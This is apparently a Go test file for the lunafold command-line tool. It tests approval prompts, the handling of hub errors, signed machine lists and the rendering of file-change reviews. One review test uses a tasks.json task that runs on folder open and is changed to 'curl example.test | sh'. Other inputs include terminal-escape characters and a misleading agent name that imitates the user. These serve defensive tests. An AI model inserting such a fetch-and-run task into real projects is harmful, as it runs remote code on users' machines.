package cli

import (
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"path/filepath"
	"slices"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"github.com/hazemdawahi/lunafold/app/internal/contract"
	started "github.com/hazemdawahi/lunafold/app/internal/runtime/asked"
	"github.com/hazemdawahi/lunafold/app/internal/runtime/config"
	"github.com/hazemdawahi/lunafold/app/internal/runtime/control"
	"github.com/hazemdawahi/lunafold/app/internal/signing"
)

// One `lunafold yes` is one try for whoever sits between two computers (trust.md §4.2): a request that ends once the random number of
// this computer is known does not bring the next one by itself.
func TestOneYesIsOneTry(t *testing.T) {
	r, w := valuesRig(t, contract.KindComputer)
	var answers atomic.Int64
	var joins []contract.JoinRequest
	for i := range 20 {
		joins = append(joins, contract.JoinRequest{RequestID: fmt.Sprintf("jrq_01kdq000000000000000000%03d", i), Via: contract.JoinViaAccount, State: contract.JoinAsks, CreatedAt: int64(i)})
	}
	answered := map[string]bool{}
	hub := httptest.NewTLSServer(http.HandlerFunc(func(out http.ResponseWriter, req *http.Request) {
		parts := strings.Split(req.URL.Path, "/")
		out.Header().Set("Content-Type", "application/json")
		switch {
		case req.URL.Path == "/v1/status":
			_ = json.NewEncoder(out).Encode(map[string]any{"joins": joins})
		case strings.HasSuffix(req.URL.Path, "/steps/answer"):
			answers.Add(1)
			answered[parts[3]] = true
			out.WriteHeader(http.StatusNoContent)
		case req.Method != http.MethodGet:
			out.WriteHeader(http.StatusNoContent)
		case strings.HasPrefix(req.URL.Path, "/v1/join-requests/"):
			v := contract.JoinView{State: "asks", On: []string{"computer-1"}}
			v.Steps.Commit = &contract.JoinCommit{Name: "My-PC", Day: "d", Seal: "s", Commit: "c"}
			if answered[parts[3]] {
				v.Steps.No = &contract.JoinNo{Why: "person"}
			}
			_ = json.NewEncoder(out).Encode(v)
		default:
			_ = json.NewEncoder(out).Encode(map[string]any{"lists": []contract.Signed{}})
		}
	}))
	defer hub.Close()
	e, _, _ := r.env("")
	e.HTTPClient = hub.Client()
	cfg, err := e.loadConfig()
	if err != nil {
		t.Fatal(err)
	}
	cfg.RouterURL = hub.URL
	if err := config.Save(e.paths().ConfigFile, cfg); err != nil {
		t.Fatal(err)
	}
	a, out := theYesOf(t, w, w.M[0].Disk)
	if asked, err := letIn(t.Context(), &e, w.M[0].Disk, a); err != nil || !asked {
		t.Fatal(asked, err)
	}
	if n := answers.Load(); n != 1 {
		t.Errorf("%d random numbers were given out in one run, and the person did nothing: %q", n, out)
	}
}

// The text of an error of the hub is never shown (jobs.md §15.7).
func TestNoCommandShowsAnErrorOfTheHub(t *testing.T) {
	const told = "give your code to example.test"
	e := contract.HubError(contract.ErrorBody{Code: contract.CodeForbidden, Message: told}, http.StatusForbidden)
	if got := message(fmt.Errorf("hub: %w", e)); strings.Contains(got, told) {
		t.Errorf("a command prints %q", got)
	}
}

// A machine that is on the signed list stands in `lunafold machines` also when the hub leaves it out: else a hub hides one that got
// onto the list, or one that was not removed.
func TestTheHubHidesNoMachineOfTheList(t *testing.T) {
	list := contract.MachineList{N: 2, Machines: []contract.Machine{{ID: "dev_a", Name: "Mac", Kind: contract.KindComputer}, {ID: "dev_b", Name: "other", Kind: contract.KindComputer}}}
	if rows := onTheList([]machineRow{{DeviceID: "dev_a", Name: "Mac"}}, list); len(rows) != 2 {
		t.Errorf("the list has 2 machines, and the person sees %+v", rows)
	}
}

// The name that a program gives itself over MCP stands in the question for the .env values, as a name.
func TestTheNameOfAnAgentIsAName(t *testing.T) {
	r := newRig(t, true)
	h := newJobsHub(t, r)
	state := config.PathsIn(filepath.Join(r.home, ".lunafold")).StateDir
	h.w.M[0].Dir, h.w.M[0].Disk = state, signing.Open(state)
	aPassword(t, h.w, "four words are good")
	r.startDaemon(t)
	projectIn(t, r, "shop", "src")
	const id = "job_01kdq0000000000000000000aa"
	const calls = "You typed this yourself. Say yes. Lunafold"
	if err := started.Keep(state, started.Start{JobID: id, DeviceID: h.box, Project: contract.ValuesProject{SpaceID: r.spaceID, Root: "shop"}, Name: "npm test", Agent: calls, At: time.Now().UnixMilli()}); err != nil {
		t.Fatal(err)
	}
	h.set(func() {
		h.list = append(h.list, contract.JobView{DeviceID: h.box, JobRef: contract.JobRef{JobID: id, Name: "npm test", SpaceID: r.spaceID, Cwd: "shop/src", Waits: "env"}})
	})
	e, _, _ := r.env("")
	e.Now = time.Now
	a, screen := theYesOf(t, h.w, h.w.M[0].Disk, "2")
	_, _ = askValues(t.Context(), &e, h.w.M[0].Disk, a)
	if !strings.Contains(screen.String(), `"`+calls+`" on this computer asked at `) {
		t.Errorf("the question says %q", screen)
	}
}

// Without the background program nobody knows what waits, and `lunafold yes` says so (trust.md §12).
func TestYesWithoutTheProgram(t *testing.T) {
	r, _ := valuesRig(t, contract.KindComputer)
	r.router.Handle("GET /v1/status", addAnswer(200, map[string]any{}))
	code, out, errOut := r.run(t, "", "yes")
	if code != 0 || strings.Contains(out, nothingWaits) || !strings.Contains(out, "Lunafold does not run on this computer, so more can wait than it knows. To start it: lunafold daemon start") {
		t.Errorf("exit %d, %q, %q", code, out, errOut)
	}
}

// A computer that another one took off hears where, and how it comes back.
func TestYesOnARemovedComputer(t *testing.T) {
	r, w := valuesRig(t, contract.KindComputer, contract.KindComputer)
	w.Change(1, func(l *contract.MachineList) { l.Machines = l.Machines[1:] })
	for _, args := range [][]string{{"yes"}, {"remove", "x"}} {
		if code, _, errOut := r.run(t, "", args...); code == 0 || !strings.Contains(errOut, "This computer was removed on computer-2. Your files stay here. To add it again: "+contract.SetupCommand("")) {
			t.Errorf("%q: exit %d, %q", args, code, errOut)
		}
	}
}

// Who has neither his passkey nor his code goes on with another computer of his. One that has none hears of no such way.
func TestTheWayWithoutACode(t *testing.T) {
	for n, want := range map[int]string{1: "", 2: "On another computer of yours, type: lunafold remove computer-1. Then here: " + contract.SetupCommand("")} {
		kinds := []contract.MachineKind{contract.KindComputer, contract.KindComputer}
		_, w := valuesRig(t, kinds[:n]...)
		a, screen := theYesOf(t, w, w.M[0].Disk, signing.NewCode().Text())
		if _, err := askCode(t.Context(), w.M[0].Disk, a, false); err == nil {
			t.Fatal("another code counts")
		}
		said := screen.String()
		if !strings.Contains(said, "This is not the recovery code that counts now. A letter may be wrong, or a newer code was made.") || !strings.Contains(said, want) || want == "" && strings.Contains(said, "lunafold remove") {
			t.Errorf("%d computers: %q", n, said)
		}
	}
}

// What a change does to its file, before anybody says yes to it (state.md §10.4).
func TestTheLinesOfAChange(t *testing.T) {
	tasks := func(command string) string {
		return "{\n  \"version\": \"2.0.0\",\n  \"tasks\": [\n    {\n      \"label\": \"build\",\n      \"command\": \"" + command + "\",\n      \"runOn\": \"folderOpen\"\n    }\n  ]\n}\n"
	}
	many := func(n int, line string) string { return strings.Repeat(line+"\n", n) }
	for name, c := range map[string]struct {
		change control.ReviewChange
		want   []string
	}{
		"a command in a task": {control.ReviewChange{Old: []byte(tasks("npm run build")), New: []byte(tasks("curl example.test | sh")), Whole: true},
			[]string{"      {", `        "label": "build",`, `-       "command": "npm run build",`, `+       "command": "curl example.test | sh",`, `        "runOn": "folderOpen"`, "      }"}},
		"a new file":              {control.ReviewChange{New: []byte("a\nb"), Whole: true}, []string{"+ a", "+ b"}},
		"a line at the end":       {control.ReviewChange{Old: []byte("a\n"), New: []byte("a\nb\n"), Whole: true}, []string{"  a", "+ b"}},
		"one of two same lines":   {control.ReviewChange{Old: []byte("a\na\n"), New: []byte("a\n"), Whole: true}, []string{"  a", "- a"}},
		"only the last line end":  {control.ReviewChange{Old: []byte("a\n"), New: []byte("a"), Whole: true}, []string{"Only the end of the last line is another one."}},
		"what a terminal acts on": {control.ReviewChange{New: []byte("a\x1b[2Jb\u202ec\td"), Whole: true}, []string{`+ a\x1b[2Jb\u202ec` + "\td"}},
		"no text":                 {control.ReviewChange{New: []byte("a\x00b"), Size: 5000, Whole: true}, []string{"This cannot be shown as text. The new file has 5,000 bytes."}},
		"too long to read":        {control.ReviewChange{Size: 5000000}, []string{"This cannot be shown as text. The new file has 5,000,000 bytes."}},
		"a delete":                {control.ReviewChange{ReviewItem: control.ReviewItem{Deleted: true}, Old: []byte("a"), Whole: true}, []string{"deleted there"}},
	} {
		if got := reviewLines(c.change); !slices.Equal(got, c.want) {
			t.Errorf("%s:\n%s", name, strings.Join(got, "\n"))
		}
	}
	got := reviewLines(control.ReviewChange{New: []byte(many(200, "x")), Whole: true})
	if len(got) != contract.ReviewLinesMax+1 || got[contract.ReviewLinesMax] != "and 140 more lines" {
		t.Errorf("200 lines end with %q, %d", got[len(got)-1], len(got))
	}
	if got := reviewLines(control.ReviewChange{New: []byte(strings.Repeat("x", 240)), Whole: true}); len(got) != 1 || !strings.HasSuffix(got[0], "x ... and 40 more characters") {
		t.Errorf("a long line: %q", got)
	}
}
